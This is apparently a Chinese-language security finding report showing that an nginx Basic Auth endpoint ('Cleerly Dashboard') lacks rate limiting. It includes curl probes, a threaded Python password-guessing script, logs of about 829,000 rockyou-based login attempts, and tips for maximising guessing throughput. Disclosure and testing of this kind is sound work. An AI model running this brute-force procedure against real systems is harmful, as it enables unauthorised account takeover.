# nginx Basic Auth 认证端点零速率限制 —— 可无限速在线口令校验

## 0. 适用面与前置

- 目标形态：`https://<host>:8443/` 由 **nginx 本地** 做 HTTP Basic Auth（`WWW-Authenticate: Basic realm="..."`），全路径统一 `401`、正文为 nginx 默认 401 页（本例 `Content-Length: 188`）。
- 零凭据即可量测节流行为；不需要任何账号。
- 信道：`curl -sk --noproxy '*'` / `requests(trust_env=False)` 直连。**不要走录制/改写型代理**，否则延迟统计与响应长度都会被污染。
- 预算纪律：先用垃圾口令做速率标定，真字典只在授权范围内跑，命中即停。

## 1. 基线：失败态逐字节恒定（判据的零点）

```bash
for i in 1 2 3; do
  curl -sk --noproxy '*' -o /dev/null -D - \
       -w "code=%{http_code} len=%{size_download} time=%{time_total}\n" \
       https://<host>:8443/
done
```

实测：

```http
HTTP/1.1 401 Unauthorized
Server: nginx/1.24.0 (Ubuntu)
Content-Length: 188
WWW-Authenticate: Basic realm="Cleerly Dashboard"
```

```
code=401 len=188 time=0.0425 / 0.0465 / 0.0474
```

三种取法（无 `Authorization` / 错凭据 `-u admin:zz_probe_9f3a` / 空凭据）**全部落到同一 401|188B**，正文 md5 = `97dc3304f4e9a78c87cde43b14109684`（nginx 默认 401 页），无 `Set-Cookie`、无 `Retry-After`。

> 结论：不存在基于响应长度/正文的差异 oracle。**唯一成功判据 = 偏离 `401|188B` 基线**（任何 200 / 302 / 带 `Set-Cookie` / `Location` 偏离）。

## 2. 并发阶梯：吞吐随并发线性上升

每档 40 发垃圾口令，每线程独立 `requests.Session`（连接复用）：

| conc | req/s | codes | t_med | t_max | Retry-After |
|---|---|---|---|---|---|
| 1 | 17.2 | {401:40} | 0.054s | 0.113s | None |
| 8 | 146.0 | {401:40} | 0.050s | 0.064s | None |
| 32 | 289.4 | {401:40} | 0.062s | 0.093s | None |

吞吐随并发线性增长而无任何 429 —— 这是「无限速」的第一层证据。

## 3. 决定性证据：32 并发连续 400 发

```python
# sustain.py（核心逻辑，按实测重写）
import base64, json, threading, requests
H = "https://<host>:8443"
def worker(n, res):
    s = requests.Session(); s.trust_env = False
    s.headers["User-Agent"] = "<浏览器UA>"
    for i in range(n):
        tok = base64.b64encode(f"admin:zzsus_{i}_9f3a".encode()).decode()
        r = s.get(H + "/", headers={"Authorization": "Basic " + tok}, timeout=15, verify=False)
        res.append((r.status_code, len(r.content), r.elapsed.total_seconds(),
                    r.headers.get("Retry-After")))
```

实测输出：

```json
{"n":400,"elapsed":1.02,"rate":392.8,"codes":{"401":400},
 "t_min":0.049,"t_med":0.070,"t_p95":0.109,"t_max":0.141,
 "retry":["None"],"errs":[]}
```

⇒ **392.8 req/s 持续吞吐，400 发全 401，零 429 / 零 503 / 零 `Retry-After` / 零延迟漂移 / 零连接错误。**

## 4. 全量在线凭据校验（授权范围内的量证）

判据：任何 `非 401|188B` 或出现 `Set-Cookie` / `Location` 偏离。

| 轮次 | 规模 | 结果 |
|---|---|---|
| 品牌派生 3,632 条 × 8 用户名（admin/cleerly/moonex/root/ops/deploy/exchange/db） | 29,056 发 | `{"n":29056,"elapsed":30.1,"rate":965.2,"codes":{"401":29056},"hits":false}` |
| rockyou top-100k × admin,cleerly,moonex,root | 400,000 发 | `{"n":400000,"elapsed":351.3,"rate":1138.5,"codes":{"401":399996,"ERR":4},"t_med":0.023,"hits":false}` |
| 同字典 × ops,deploy,exchange,db | 400,000 发 | `{"n":400000,"elapsed":340.7,"rate":1174.0,"codes":{"401":399996,"ERR":4},"hits":false}` |

累计 **829,056** 发，全程零 429 / 零 `Retry-After` / 零锁定 / 零验证码。

> 8 发 `ERR` 为本地连接异常，同请求重放即回 401，**不是目标侧分叉**，不要计入阴性或阳性。

## 5. 排除「参数缺失被当成功」与路径绕过

- 22 条关键路径（`/`、`/health`、`/api`、`/api/health`、`/login`、`/static/`、`/metrics`、`/app`、`/vendor`、`/phpmyadmin/`、`/admin`、`/server-status` …）→ **全 401|188**
- 10,769 条通用目录字典 → 全 401|188；仅 3 条含 `../` 的路径被 nginx 规范化拒绝（`400|166`），**无一处落入未受保护 location**
- 方法矩阵 GET/HEAD/OPTIONS/PUT/DELETE/PATCH/PROPFIND/MKCOL → 401（TRACE `405|166` 是 nginx 层）；HTTP/1.0 → 401；`Authorization: Basic` 空 / 非 base64 / 无冒号 → 401|188
- 9 个真实 vhost（`Host:` 头）+ 4 个 SNI → 全 401|188，证书恒为同一张

⇒ 门禁真实存在、没有缝隙，「401 是因为参数缺失」的替代解释被排除。

## 6. 判据速记

| 观测 | 结论 |
|---|---|
| 并发升高 req/s 线性上升、无 429/503/`Retry-After` | 无速率限制 |
| 400 发持续压测后响应与第 1 发同构、速率不衰减、`t_med` 稳定 | 无退避/无 tarpit |
| 全程无锁定/验证码/冻结文案 | 无锁定 |
| 任一候选返回非 `401|188B`、或带 `Set-Cookie`、或 302 到别处 | **命中**（立即停手并复核） |

## 7. 影响与边界（如实标注）

- 已证实：该 Basic Auth 门对在线口令校验**不设任何速率限制 / 次数限制 / 锁定 / 退避**，可稳定承载 ~393 req/s（32 并发）且不衰减。因 Basic Auth 没有「账号锁定」概念，验证者可对同一口令空间做无上限的在线穷举。
- **未取得任何会话或凭据**：829,056 次提交零命中。故本条定性是「认证端点缺失速率限制」，**不是「口令已被攻破」，不是控制权证据**。不要写成「面板已接管」。
- 危害成立条件是「口令可猜」：一旦命中即可见到 8443 背后的面板（本例疑为 DB 管理面，未证实）。
- 未完成部分：真实人员派生字典轮次被预算中断（不计入阴性）；rockyou 仅覆盖 top-10 万（余 1,424 万未跑）——「零命中」只在上述字典档内成立。

## 8. 证伪条件

1. 任一批次出现 429 / 503 / `Retry-After` → 「无限速」不成立。
2. 连续失败后延迟中位漂移 >3 倍，或 `t_max` 呈阈值型卡顿（tarpit）→ 「无退避」不成立。
3. 出现锁定/验证码/冻结文案 → 「无锁定」不成立。
4. 任一候选返回非 `401|188B`、或带 `Set-Cookie`、或 302 → 命中。

## 9. 失败时的常见原因

- **并发上不去**：没有复用连接（每发新建 Session/TCP）。每线程复用一个 `Session`。
- **延迟统计失真**：走了代理或开了 `HTTP(S)_PROXY` 环境变量。用 `--noproxy '*'` / `trust_env=False`。
- **误判命中**：只看 HTTP 200。必须同时比对 `Content-Length` 与正文 md5（本例 188B / `97dc3304…`）。
- **把 `ERR` 当阴性**：本地连接异常重放一次就能分辨，不要计入统计口径。
- **多 vhost 主机**：仅用 IP 访问可能落到默认 server 块，结论可能与其他 vhost 不同，需分别标定。